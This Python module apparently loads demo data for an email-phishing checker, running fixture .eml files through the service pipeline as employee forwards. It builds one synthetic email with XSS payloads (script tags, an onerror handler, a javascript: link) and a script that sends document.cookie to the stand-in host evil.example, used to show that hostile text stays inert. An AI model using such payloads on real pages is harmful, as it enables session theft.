"""Demo data: run .eml files through the real service path into a database.

Each file is wrapped as an employee's forward-as-attachment and handled by
runner.process_message, the same code the mailbox service runs, with a fake
SMTP sender and no network: DNS answers come from dns_records.json in the
same folder when it exists (the fixtures have one), and the analyzer
settings match the synthetic fixtures, so verdicts equal the tests'. Received times are spread
over the past weeks so the overview chart has something to show. One extra
email carries script tags in its subject and body, to see on screen that
hostile text stays inert.
"""

from __future__ import annotations

import email
from datetime import datetime, timedelta, timezone
from email import policy
from email.message import EmailMessage
from email.utils import make_msgid
from pathlib import Path

from emailcheck.analyzers.headers import HeaderAnalyzerConfig
from emailcheck.forward import parse_submission
from emailcheck.analyzers.links import LinksConfig
from emailcheck.intel.dns import OfflineResolver, RecordedResolver
from emailcheck.pipeline import Sources
from emailcheck.service.config import ServiceConfig
from emailcheck.service.mail import IncomingMessage
from emailcheck.service.runner import process_message
from emailcheck.service.store import Store

DEMO_DOMAIN = "demo.example"
EMPLOYEES = ("dana", "yossi", "noa", "avi")

# Settings the synthetic fixtures were written for (see tests/test_verdict.py).
FIXTURE_MAIL_SERVER = "mx.fabrikam.example"
FIXTURE_PROTECTED_DOMAIN = "contoso-bank.example"


def demo_sources(eml_dir: Path) -> Sources:
    recordings = Path(eml_dir) / "dns_records.json"
    return Sources(
        resolver=RecordedResolver.from_file(recordings) if recordings.is_file() else OfflineResolver(),
        headers_config=HeaderAnalyzerConfig(
            trusted_authserv_ids=frozenset({FIXTURE_MAIL_SERVER}),
            internal_hosts=frozenset({FIXTURE_MAIL_SERVER}),
        ),
        links_config=LinksConfig(protected_domains=frozenset({FIXTURE_PROTECTED_DOMAIN})),
    )

XSS_SUBJECT = '<script>alert("xss")</script> Urgent <img src=x onerror=alert(1)>'
XSS_BODY_HTML = (
    "<p>Please log in: <a href='javascript:alert(1)'>here</a></p>"
    "<script>document.location='http://evil.example/?c='+document.cookie</script>"
)


class _DiscardSender:
    def send(self, message: EmailMessage) -> None:
        pass


def _config() -> ServiceConfig:
    return ServiceConfig(
        imap_host="", imap_port=993, imap_user="", imap_password="", imap_folder="INBOX",
        smtp_host="", smtp_port=587, smtp_user="", smtp_password="", smtp_security="starttls",
        reply_from=f"checker@{DEMO_DOMAIN}",
        allowed_senders=frozenset({f"@{DEMO_DOMAIN}"}),
        require_sender_auth=False,
        trusted_authserv_ids=frozenset(),
        rate_limit_per_sender_per_hour=10**6,
        rate_limit_total_per_hour=10**6,
        database_path="",
        raw_retention_days=30,
        poll_seconds=60,
        delete_from_mailbox=False,
    )


def _as_employee(raw: bytes, employee: str) -> bytes:
    """A file that is already a forward: only the forwarder changes."""
    parsed = email.message_from_bytes(raw, policy=policy.default)
    del parsed["From"]
    parsed["From"] = f"{employee}@{DEMO_DOMAIN}"
    del parsed["Message-ID"]
    parsed["Message-ID"] = make_msgid(domain=DEMO_DOMAIN)
    return parsed.as_bytes()


def _forward(original: bytes, employee: str) -> bytes:
    msg = EmailMessage()
    msg["From"] = f"{employee}@{DEMO_DOMAIN}"
    msg["To"] = f"checker@{DEMO_DOMAIN}"
    msg["Subject"] = "Fwd: suspicious?"
    msg["Message-ID"] = make_msgid(domain=DEMO_DOMAIN)
    msg.set_content("Is this real?")
    msg.add_attachment(email.message_from_bytes(original, policy=policy.default))
    return msg.as_bytes()


def _xss_email() -> bytes:
    msg = EmailMessage()
    msg["From"] = '"<b>IT</b> <script>x</script>" <it@evil-login.example>'
    msg["To"] = f"dana@{DEMO_DOMAIN}"
    msg["Subject"] = XSS_SUBJECT
    msg["Message-ID"] = make_msgid(domain="evil-login.example")
    msg.set_content("Verify your password now: http://evil-login.example/verify <script>alert(2)</script>")
    msg.add_alternative(XSS_BODY_HTML, subtype="html")
    return msg.as_bytes()


def load_demo(eml_dir: Path, store: Store, now: datetime | None = None) -> list[str]:
    now = now or datetime.now(timezone.utc)
    files = sorted(Path(eml_dir).glob("*.eml"))
    if not files:
        raise FileNotFoundError(f"no .eml files in {eml_dir}")
    originals = [(f.name, f.read_bytes()) for f in files] + [("xss-demo", _xss_email())]
    sources = demo_sources(eml_dir)
    outcomes: list[str] = []
    for i, (name, raw) in enumerate(originals * 2):  # twice, for a fuller chart
        employee = EMPLOYEES[i % len(EMPLOYEES)]
        if parse_submission(raw).forward_type != "none":
            submission = _as_employee(raw, employee)
        else:
            submission = _forward(raw, employee)
        when = now - timedelta(days=(i * 5) % 70, hours=i)
        outcome = process_message(
            IncomingMessage(str(i), submission, len(submission)),
            config=_config(), store=store, sender=_DiscardSender(), sources=sources, now=when,
        )
        outcomes.append(f"{name}: {outcome}")
    return outcomes
